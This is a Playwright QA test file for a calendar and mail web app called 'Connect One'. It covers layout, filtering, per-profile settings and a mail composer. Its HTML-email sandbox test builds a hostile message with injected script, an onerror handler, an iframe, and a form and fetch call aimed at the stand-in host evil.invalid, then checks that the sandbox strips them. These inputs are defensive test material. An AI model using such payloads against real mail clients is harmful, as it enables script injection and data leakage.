"""Synthetic browser QA for Connect One. No real accounts or network access."""
from functools import partial
from http.server import ThreadingHTTPServer, SimpleHTTPRequestHandler
from pathlib import Path
from threading import Thread
from tempfile import TemporaryDirectory
from playwright.sync_api import sync_playwright, expect
ROOT = Path(__file__).resolve().parents[2]
server = ThreadingHTTPServer(("127.0.0.1", 0), partial(SimpleHTTPRequestHandler, directory=str(ROOT)))
Thread(target=server.serve_forever, daemon=True).start()
base = f"http://127.0.0.1:{server.server_port}"
try:
    with sync_playwright() as pw:
        browser = pw.chromium.launch(headless=True)
        for width, height in [(384,832),(400,867),(320,640),(832,384)]:
            context = browser.new_context(viewport={"width":width,"height":height}, device_scale_factor=1, is_mobile=True, has_touch=True)
            errors, external = [], []
            def restrict(route):
                if route.request.url.startswith(base+"/"):
                    route.continue_()
                else:
                    external.append(route.request.url)
                    route.abort()
            context.route("**/*", restrict)
            page = context.new_page()
            page.on("pageerror", lambda error: errors.append(str(error)))
            page.goto(base+"/sh9/connect-one/?profile=m&lang=hu")
            expect(page.locator("#demoNotice")).to_contain_text("MINTAADATOK")
            expect(page.locator("#profile")).to_have_text("Mónika")
            expect(page.locator(".co-item")).to_have_count(8)
            expect(page.locator(".co-chipbar .co-chip")).to_have_count(6)
            def geometry():
                g=page.evaluate("""() => {
                    const box = s => document.querySelector(s).getBoundingClientRect();
                    const m=box('main'), n=box('.co-dock'), h=box('.co-header');
                    return {width: document.documentElement.scrollWidth,
                      viewport: innerWidth, height: innerHeight,
                      mainTop:m.top,mainBottom:m.bottom,mainHeight:m.height,
                      dockTop:n.top,dockBottom:n.bottom,headerBottom:h.bottom,
                      slots:document.querySelectorAll('.co-dock > a').length};
                }""")
                assert g["width"] <= g["viewport"]+1, g
                assert g["mainHeight"] > 60 and g["mainBottom"] <= g["dockTop"]+1, g
                assert g["dockBottom"] <= g["height"]+1 and g["mainTop"] > g["headerBottom"], g
                assert g["slots"] == 5, g
            geometry()
            page.locator(".co-chipbar button").filter(has_text="Outlook").click()
            expect(page.locator(".co-item")).to_have_count(2)
            page.locator(".co-chipbar button").filter(has_text="Összes").click()
            page.locator(".co-search").fill("összefoglaló")
            expect(page.locator(".co-item")).to_have_count(1)
            page.locator(".co-item").click()
            expect(page.locator(".co-detail")).to_contain_text("Szimulált tartalom")
            page.locator('[data-view="month"]').click()
            expect(page.locator(".co-day")).to_have_count(42)
            expect(page.locator(".co-day[aria-pressed=true]")).to_have_count(1)
            expect(page.locator(".co-item")).to_have_count(2)
            geometry()
            page.locator(".co-day[aria-label^='2026-12-27']").click()
            expect(page.locator(".co-item")).to_have_count(1)
            page.get_by_role("button",name="Következő hónap").click()
            expect(page.locator(".co-month-title")).to_contain_text("január")
            page.locator('[data-view="agenda"]').click()
            expect(page.locator(".co-item")).to_have_count(6)
            geometry()
            page.locator('[data-view="settings"]').click()
            page.locator("#density").select_option("compact")
            page.locator("#pref-colors-0").fill("#ff8800")
            page.locator("#pref-visible-0").uncheck()
            page.locator("#pref-notifications-0").uncheck()
            page.locator('[data-view="agenda"]').click()
            expect(page.locator(".co-item")).to_have_count(4)
            page.locator("#profile").click()
            expect(page.locator("#profile")).to_have_text("Zsolt")
            expect(page.locator("html")).to_have_attribute("data-owner","z")
            expect(page.locator(".co-item")).to_have_count(6)
            page.locator('[data-view="settings"]').click()
            expect(page.locator("#density")).to_have_value("normal")
            expect(page.locator("#pref-visible-0")).to_be_checked()
            page.locator("#profile").click()
            expect(page.locator("#density")).to_have_value("compact")
            expect(page.locator("#pref-colors-0")).to_have_value("#ff8800")
            expect(page.locator("#pref-notifications-0")).not_to_be_checked()
            page.reload()
            page.locator('[data-view="settings"]').click()
            expect(page.locator("#density")).to_have_value("compact")
            page.locator("#language").click()
            expect(page.locator("#demoNotice")).to_contain_text("SAMPLE DATA ONLY")
            geometry()
            expect(page.locator(".co-widget-config")).to_have_count(4)
            expect(page.locator("#demo-mail-showTitles")).not_to_be_checked()
            page.locator("#demo-mail-showTitles").check()
            expect(page.locator(".co-widget-config").first.locator(".co-widget-preview")).to_contain_text("Holiday greetings")
            page.locator("#demo-mail-opacity").fill("0")
            assert page.locator(".co-widget-config").first.locator(".co-widget-preview").evaluate("(el) => getComputedStyle(el).getPropertyValue('--widget-opacity').trim()") == "0"
            page.get_by_role("button",name="+ Widget",exact=True).click()
            expect(page.locator(".co-widget-config")).to_have_count(5)
            page.locator("#profile").click()
            expect(page.locator(".co-widget-config")).to_have_count(4)
            expect(page.locator("#demo-mail-showTitles")).not_to_be_checked()
            page.locator("#profile").click()
            expect(page.locator(".co-widget-config")).to_have_count(5)
            expect(page.locator("#demo-mail-showTitles")).to_be_checked()
            expect(page.locator("#demo-mail-opacity")).to_have_value("0")
            geometry()
            panel=page.locator(".co-widget-config").first
            panel.get_by_text("Android settings transfer",exact=True).click()
            panel.get_by_role("button",name="Export",exact=True).click()
            code=panel.locator(".co-transfer").input_value()
            assert code.startswith("SHOCO1:0,1,0,") and len(code)<512, code
            panel.get_by_role("button",name="Import",exact=True).click()
            expect(page.locator("#demo-mail-opacity")).to_have_value("0")
            expect(page.locator("#demo-mail-showTitles")).to_be_checked()
            page.get_by_text("Individual notifications",exact=True).first.click()
            page.locator("#sound-0").select_option("silent")
            page.locator("#quiet-0").check()
            page.locator("#start-0").fill("21:30")
            page.locator("#profile").click()
            page.get_by_text("Individual notifications",exact=True).first.click()
            expect(page.locator("#sound-0")).to_have_value("system")
            expect(page.locator("#quiet-0")).not_to_be_checked()
            page.locator("#profile").click()
            page.get_by_text("Individual notifications",exact=True).first.click()
            expect(page.locator("#sound-0")).to_have_value("silent")
            expect(page.locator("#quiet-0")).to_be_checked()
            expect(page.locator("#start-0")).to_have_value("21:30")
            assert not errors, errors
            assert not external, external
            print(f"PASS {width}x{height}: mailbox, calendar, agenda, settings, profile isolation, fixed dock, bilingual UI, no external traffic")
            context.close()
        # HTML email is untrusted; only the synthetic approved image may be loaded.
        import base64
        context = browser.new_context(viewport={"width":400,"height":867})
        observed = []
        photo = "https://images.example.invalid/photo.png"
        png = base64.b64decode("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+a0uUAAAAASUVORK5CYII=")
        def mail_route(route):
            url = route.request.url
            if url.startswith(base+"/"):
                route.continue_()
            else:
                observed.append(url)
                if url == photo:
                    route.fulfill(status=200,content_type="image/png",body=png)
                else:
                    route.abort()
        context.route("**/*",mail_route)
        page = context.new_page()
        page.goto(base+"/sh9/connect-one/live.html")
        result = page.evaluate("""async () => {
          const {createMailFrame}=await import('./mail-html-renderer.mjs');
          const html='<p style="color:#334455">Formatted <b>message</b></p><img src="https://images.example.invalid/photo.png" onerror="parent.testLeak=1" srcset="https://evil.invalid/srcset.png 2x"><img src="cid:local-image"><img src="http://evil.invalid/insecure.png"><img src="https://127.0.0.1/local.png"><script>parent.testLeak=1;fetch("https://evil.invalid/script")<'+ '/script><iframe src="https://evil.invalid/frame"></iframe><form action="https://evil.invalid/form"><input></form><svg><image href="https://evil.invalid/svg"/></svg><a href="https://evil.invalid/link">Link</a>';
          const r=createMailFrame(html);document.querySelector('main').append(r.frame);return {shown:r.imagesShown,unavailable:r.imagesUnavailable,links:r.links};
        }""")
        assert result == {"shown":1,"unavailable":3,"links":[{"url":"https://evil.invalid/link","label":"Link"}]}, result
        frame = page.frame_locator(".co-mail-frame")
        expect(frame.locator("b")).to_have_text("message")
        expect(frame.locator("img")).to_have_count(1)
        frame.locator("img").evaluate("(el) => el.decode()")
        assert frame.locator("img").evaluate("(el) => el.complete && el.naturalWidth > 0")
        assert page.locator(".co-mail-frame").get_attribute("sandbox") == ""
        assert frame.locator("script,iframe,form,svg,a,[onerror],[srcset]").count() == 0
        assert page.evaluate("window.testLeak === undefined")
        assert observed == [photo], observed
        page.evaluate("document.querySelector('.co-mail-frame').remove()")
        context.close()
        print("PASS HTML email sandbox: default HTTPS image, no referrer, active content and unsupported sources excluded")
        context = browser.new_context(viewport={"width":400,"height":867})
        context.route("**/*", lambda route: route.continue_() if route.request.url.startswith(base+"/") else route.abort())
        page=context.new_page()
        page.goto(base+"/sh9/connect-one/live.html")
        page.evaluate("""async () => {
          const {createMailComposer}=await import('./mail-compose.mjs');
          window.mailCalls=[];document.querySelector('main').replaceChildren(createMailComposer({action:'send',accountLabel:'Synthetic Outlook',onCancel:()=>{},onSubmit:async p=>{window.mailCalls.push(p);return {action:'send',accepted:true}}}));
        }""")
        send=page.get_by_role("button",name="Küldés",exact=True)
        expect(send).to_be_disabled()
        page.locator('[name=to]').fill("a@example.invalid")
        page.locator('[name=subject]').fill("Test")
        page.locator('[name=body]').fill("Synthetic body")
        page.locator(".co-compose-confirm input").check()
        expect(send).to_be_enabled()
        page.locator('[name=body]').fill("Updated body")
        expect(send).to_be_disabled()
        page.locator(".co-compose-confirm input").check()
        send.click()
        expect(page.locator(".co-compose [role=status]")).to_contain_text("elfogadta")
        expect(send).to_be_disabled()
        assert page.evaluate("window.mailCalls.length") == 1
        context.close()
        print("PASS mail compose: explicit confirmation, edits invalidate confirmation, one synthetic acceptance")
        browser.close()
finally:
    server.shutdown()
